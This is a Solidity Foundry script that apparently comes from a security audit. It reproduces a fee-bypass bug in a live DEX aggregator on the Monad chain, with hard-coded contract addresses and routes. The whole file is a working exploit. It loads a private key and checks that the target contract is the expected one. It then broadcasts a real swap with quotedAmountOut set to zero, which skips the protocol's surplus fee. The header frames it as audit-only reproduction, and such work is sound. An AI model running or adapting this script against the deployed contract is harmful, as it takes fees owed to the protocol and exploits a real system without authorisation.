// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function deposit() external payable;
}
struct Route {
    address router;
    uint8 routerType;
    address tokenIn;
    address tokenOut;
    bytes path;
    uint16 weight;
    uint256 minAmountOut;
}
struct SwapParams {
    address tokenIn;
    address tokenOut;
    uint256 amountIn;
    uint256 minAmountOut;
    Route[] routes;
    address recipient;
    uint256 deadline;
    uint256 quotedAmountOut;
}
interface ICoreAggregator {
    function swap(SwapParams calldata p) external payable returns (uint256);
    function owner() external view returns (address);
    function feeReceiver() external view returns (address);
    function feeBps() external view returns (uint16);
    function surplusShareBps() external view returns (uint16);
    function paused() external view returns (bool);
}

/// @title EX-215 Dirol quotedAmountOut fee-bypass reproduction (NO-GO / audit only)
/// @notice Live route captured at block 133686203. With quotedAmountOut=0 the 32% surplus
///         fee is suppressed (zero fee to feeReceiver) and the recipient keeps full output.
///         This is fee avoidance on the caller's own swap, not cash profit: the trade
///         loses gas and the all-in economics are negative. Keys from env only; run via run.sh.
contract FeeBypass is Script {
    address constant CORE = 0x646462f4d0168A94fE1884c8ae82148a3618A18d;
    address constant WMON = 0x3bd359C1119dA7Da1D913D1C4D2B7c461115433A;
    address constant USDC = 0x754704Bc059F8C67012fEd69BC8A327a5aafb603;
    address constant FEE = 0x14F6c3B887d12147B80a0172099Db0E62D368653;
    address constant IMPL = 0x41C5f86c0318b857dEC0c8d6B973A858f718A17d;
    address constant OWNER = 0x9603e52146d02Aa2eD5B6A71E43933ac07940B12;
    bytes32 constant IMPL_SLOT = 0x360894a13BA1A3210667c828492Db98dcA3e2076cc3735a920a3ca505d382bbc;

    function _routes() internal pure returns (Route[] memory rs) {
        rs = new Route[](2);
        rs[0] = Route(
            0x000799B28aE9C3E9ca70B7Ff67b191519ab80fee,
            7,
            WMON,
            0x00000000eFE302BEAA2b3e6e1b18d08D69a9012a,
            hex"000000000000000000000000000000000000000000000000000000000000004000000000000000000000000000000000000000000000000000000000000000a000000000000000000000000000000000000000000000000000000000000000020000000000000000000000003bd359c1119da7da1d913d1c4d2b7c461115433a00000000000000000000000000000000efe302beaa2b3e6e1b18d08d69a9012a00000000000000000000000000000000000000000000000000000000000000015d2e3962ae70b93a808ccba8b6f69fd23eabcff73ab6f443cf4c1b48f6ea9a97",
            10000,
            0
        );
        rs[1] = Route(
            0x3B380e190074Cb565847fbcDca295698b8d89B5f,
            12,
            0x00000000eFE302BEAA2b3e6e1b18d08D69a9012a,
            USDC,
            hex"00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001",
            10000,
            0
        );
    }

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        require(block.chainid == 143, "chain id must be 143 Monad");
        require(CORE.code.length > 0 && WMON.code.length > 0 && USDC.code.length > 0, "missing code");
        require(address(uint160(uint256(vm.load(CORE, IMPL_SLOT)))) == IMPL, "impl mismatch");
        require(ICoreAggregator(CORE).owner() == OWNER, "owner mismatch");
        require(ICoreAggregator(CORE).feeReceiver() == FEE, "feeReceiver mismatch");
        require(ICoreAggregator(CORE).feeBps() == 0, "feeBps != 0");
        require(ICoreAggregator(CORE).surplusShareBps() == 3200, "surplusShareBps != 3200");

        uint256 amountIn = vm.envOr("AMOUNT_IN", uint256(1 ether));
        uint256 quoted = vm.envOr("QUOTED_AMOUNT_OUT", uint256(0));
        uint256 minOut = vm.envOr("MIN_AMOUNT_OUT", uint256(0));
        require(amountIn > 0, "amountIn=0");
        bool wrap = vm.envOr("WRAP_MON", true);
        if (wrap) {
            require(attacker.balance >= amountIn, "attacker MON balance < AMOUNT_IN");
        } else {
            require(IERC20Like(WMON).balanceOf(attacker) >= amountIn, "attacker WMON balance < AMOUNT_IN");
        }

        SwapParams memory p = SwapParams({
            tokenIn: WMON,
            tokenOut: USDC,
            amountIn: amountIn,
            minAmountOut: minOut,
            routes: _routes(),
            recipient: attacker,
            deadline: block.timestamp + 600,
            quotedAmountOut: quoted
        });

        console2.log("EX-215 chain", block.chainid);
        console2.log("core", CORE);
        console2.log("attacker", attacker);
        console2.log("amountIn (WMON)", amountIn);
        console2.log("quotedAmountOut", quoted);
        console2.log("minAmountOut", minOut);

        vm.startBroadcast(pk);
        if (wrap) {
            IERC20Like(WMON).deposit{value: amountIn}();
        }
        IERC20Like(WMON).approve(CORE, amountIn);
        uint256 out = ICoreAggregator(CORE).swap(p);
        vm.stopBroadcast();
        console2.log("recipient USDC out (raw)", out);
    }
}
